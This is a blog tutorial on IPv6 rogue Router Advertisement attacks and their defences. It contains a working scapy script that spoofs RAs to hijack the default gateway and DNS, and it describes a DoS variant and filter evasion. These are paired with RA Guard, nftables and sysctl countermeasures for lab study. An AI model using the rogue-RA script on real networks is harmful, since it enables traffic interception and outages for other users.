---
title: "IPv6 security: rogue Router Advertisements and RA Guard"
description: "In IPv6 anyone on the link can declare itself a router with a single ICMPv6 packet. How Neighbor Discovery works, how a rogue RA is exploited with scapy and how to defend the network with RA Guard, nftables on a bridge and host hardening."
slug: "ipv6-security-ra-guard"
date: 2026-10-13T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Linux
keywords:
    - IPv6
    - Router Advertisement
    - RA Guard
    - Neighbor Discovery
    - SLAAC
    - NDP spoofing
    - SEND
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 6105 — IPv6 Router Advertisement Guard"
    description: "The RA Guard specification, the L2 filter against unauthorised Router Advertisements."
    website: https://www.rfc-editor.org/rfc/rfc6105
  - title: "RFC 3756 — IPv6 Neighbor Discovery (ND) Trust Models and Threats"
    description: "The catalogue of threats to Neighbor Discovery, from rogue routers to neighbor cache DoS."
    website: https://www.rfc-editor.org/rfc/rfc3756
  - title: "RFC 4861 — Neighbor Discovery for IP version 6"
    description: "The protocol that defines Router Advertisement, Neighbor Solicitation and Advertisement."
    website: https://www.rfc-editor.org/rfc/rfc4861
  - title: "RFC 9099 — Operational Security Considerations for IPv6 Networks"
    description: "Operational guidelines for securing IPv6 networks, including first-hop controls."
    website: https://www.rfc-editor.org/rfc/rfc9099
---

## Why it matters

On an IPv4 network, whoever runs DHCP decides the gateway. In IPv6 with [SLAAC]({{< relref "post/ipv6-slaac" >}})
it is decided by **anyone on the link** who sends a **Router Advertisement (RA)**: an unauthenticated ICMPv6 packet
that hosts accept by default. Many "IPv4 only" networks actually have IPv6 active on the hosts (Windows,
macOS and Linux enable it on their own) with nobody monitoring it: an attacker in the same VLAN can
become everyone's default gateway, intercept the traffic or break connectivity.

It is the IPv6 version of what [ARP spoofing]({{< relref "post/layer2-attacks-arp-spoofing" >}}) does in IPv4, and the
defences sit at the same level: the first hop, that is, the access switch. The threat catalogue is in RFC 3756.

## How it works

**Neighbor Discovery Protocol (NDP, RFC 4861)** replaces ARP and part of DHCP with five ICMPv6 messages:
Router Solicitation (RS, type 133), Router Advertisement (RA, 134), Neighbor Solicitation (NS, 135),
Neighbor Advertisement (NA, 136) and Redirect (137). A freshly connected host sends an RS to `ff02::2`;
routers answer with an RA carrying prefix, lifetime and flags.

```mermaid
sequenceDiagram
    participant H as Host
    participant R as Legitimate router
    participant A as Attacker
    H->>R: RS (ff02::2)
    R-->>H: RA (prefix 2001:db8:1::/64, lifetime 1800s)
    A-->>H: Fake RA (lifetime 1800s, preference High)
    Note over H: picks the attacker<br/>as default router
    H->>A: traffic to the Internet
    A->>R: forwards (man-in-the-middle)
```

There is no authentication at all: the host trusts the first (or the most "preferred") RA it sees. **SEND**
(RFC 3971) exists, which signs the messages with certificates, but operating system support is practically nil.

Scanning changes too. In IPv4 you can sweep a /24 in seconds; a /64 contains $2^{64}$ addresses and, at
$10^6$ probes per second, you need a time of

$$
t = \frac{2^{64}}{10^{6}\ \text{s}^{-1}} \approx 1{,}8\times10^{13}\ \text{s} \approx 5{,}8\times10^{5}\ \text{anni}
$$

So blind scanning doesn't work, but an attacker on the link doesn't need it: the multicast
`ff02::1` (all nodes) is enough to enumerate the hosts that answer.

## The attack

A rogue RA takes a few lines of scapy (only use it in your own lab, see below):

```python
from scapy.all import *

ra = (IPv6(src="fe80::bad:1", dst="ff02::1") /
      ICMPv6ND_RA(routerlifetime=1800, prf=1) /          # prf=1 -> High
      ICMPv6NDOptSrcLLAddr(lladdr="02:00:00:00:00:66") /
      ICMPv6NDOptPrefixInfo(prefix="2001:db8:bad::", prefixlen=64,
                            L=1, A=1, validlifetime=86400, preferredlifetime=14400) /
      ICMPv6NDOptRDNSS(dns=["2001:db8:bad::53"], lifetime=1800))   # DNS under attacker control

send(ra, iface="eth0", loop=1, inter=5)
```

The effects on the victim show up immediately:

```bash
$ ip -6 route show default
default via fe80::bad:1 dev eth0 proto ra metric 1024 expires 1796sec pref high
$ resolvectl dns eth0
Link 2 (eth0): 2001:db8:bad::53
```

The traffic goes through the attacker, who can do NAT66 and read everything, or simply drop it. The
second scenario is a DoS: an RA with `routerlifetime=0`, sent with the real router's source address, makes hosts **delete** the real default router.
No malice is even needed: a smartphone with tethering or a Windows box with Internet Connection Sharing that
sends RAs by mistake causes the same disaster. The addresses above are documentation addresses (RFC 3849).

## The defence

Countermeasures should be applied **in depth**, from the switch down to the host.

**1. RA Guard on the switch (RFC 6105).** Access ports drop incoming RAs; only the ports
towards the router may forward them. Example in Cisco IOS style:

```text {hl_lines=[2,5,8,10]}
ipv6 nd raguard policy HOST-ONLY
 device-role host
!
ipv6 nd raguard policy ROUTER-PORT
 device-role router
!
interface range GigabitEthernet1/0/1 - 40
 ipv6 nd raguard attach-policy HOST-ONLY
interface GigabitEthernet1/0/48
 ipv6 nd raguard attach-policy ROUTER-PORT
```

**2. On a Linux bridge** (the lab uses Open vSwitch or a plain bridge) you get the same result with
nftables. Access ports must not emit RAs or Redirects:

```nginx {hl_lines=[6,7]}
table bridge raguard {
  chain forward {
    type filter hook forward priority -200; policy accept;

    # user ports must not behave as routers
    iifname "veth-user*" icmpv6 type { nd-router-advert, nd-redirect } \
        log prefix "RA-GUARD " counter drop
  }
}
```

Smarter attackers get around the filters with **extension headers** or fragmentation, so that the ICMPv6 is not
where you expect it: that is why RFC 6980 forbids fragmentation of NDP, and "evolved" RA Guard inspects the
header chain. Check that the switch you buy does so.

**3. Host hardening.** Where the network is static, turn off RA acceptance, or disable
IPv6 if you really don't use it (but it is better to manage it than to ignore it):

```bash
sysctl -w net.ipv6.conf.all.accept_ra=0
sysctl -w net.ipv6.conf.all.accept_redirects=0
```

**4. Visibility.** An RA that doesn't come from your router's MAC is an event worth alerting on: `ndpmon` or a
[Suricata]({{< relref "post/ids-ips-suricata" >}}) rule with `itype:134` and the RA Guard logs sent to the
[SIEM]({{< relref "post/siem-log-correlation" >}}). For the full picture of first-hop controls see RFC 9099.

## Lab

With [containerlab and Open vSwitch]({{< relref "post/network-security-roadmap" >}}): three Linux nodes (`victim`,
`attacker`, `router` with radvd) connected to an OVS switch, all isolated from the Internet.

1. On `victim` check the default route with `ip -6 route`.
2. From `attacker` run the scapy script and watch the gateway change on `victim`.
3. Apply the nftables rules on the bridge and repeat the attack.
4. Why doesn't `accept_ra=0` on `victim` alone solve the network's problem?

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>After step 2 the <code>victim</code> shows <code>default via fe80::bad:1 ... pref high</code>. After
step 3 the table stays unchanged and the counter of the <code>RA-GUARD</code> rule goes up with every RA sent:
the attack is filtered at the first hop.</p>
<p>Point 4: <code>accept_ra=0</code> protects only that host. The others keep accepting fake RAs, and a
host with IPv6 and no static gateway loses legitimate connectivity. The right defence is at the network
level (RA Guard on the access ports), with host hardening as a second line.</p>
</details>
{{< /rawhtml >}}

## Conclusion

IPv6 is not less secure than IPv4, but it has different weak spots, and the most common is the implicit trust in NDP.
A rogue RA is easy to launch, even by accident, and just as easy to block if you filter at the
first hop. The rule: **if you don't manage it, turn it off; if you do, filter it on the access ports and
monitor it**.

**Next in the series:** [Certificate Transparency]({{< relref "post/certificate-transparency" >}}) · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
